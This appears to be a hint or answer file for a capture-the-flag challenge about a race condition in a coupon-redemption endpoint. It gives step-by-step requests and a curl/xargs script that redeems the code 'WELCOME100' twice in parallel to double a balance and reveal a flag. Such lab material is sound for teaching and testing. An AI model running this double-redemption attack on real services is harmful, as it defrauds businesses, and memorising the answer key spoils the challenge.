<!-- Vulnerability: Race Condition (check-then-act) | Sink: server.js:/redeem handler at coupon.used check + post-sleep mutation -->
## Tier 2 — Attack Chain
1. Register a user:
   - `POST TARGET_URL/register` with JSON `{"username":"attacker","password":"attacker"}`
2. Login to receive token:
   - `POST TARGET_URL/login` with same credentials
   - Extract `token` from JSON response
3. Trigger concurrent coupon redemption with same token and same code:
   - Send at least two parallel `POST TARGET_URL/redeem` requests
   - Headers: `Authorization: Bearer <TOKEN>`, `Content-Type: application/json`
   - Body: `{"code":"WELCOME100"}`
4. Check account state:
   - `GET TARGET_URL/me` with bearer token
5. When race succeeds, balance becomes `200` and response includes the flag.

## Quick Commands
```bash
TOKEN=$(curl -s -X POST TARGET_URL/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"attacker"}' | sed -E 's/.*"token":"([^"]+)".*/\1/')
seq 1 2 | xargs -I{} -P2 curl -s -X POST TARGET_URL/redeem \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"code":"WELCOME100"}'
curl -s TARGET_URL/me -H "Authorization: Bearer $TOKEN"
```
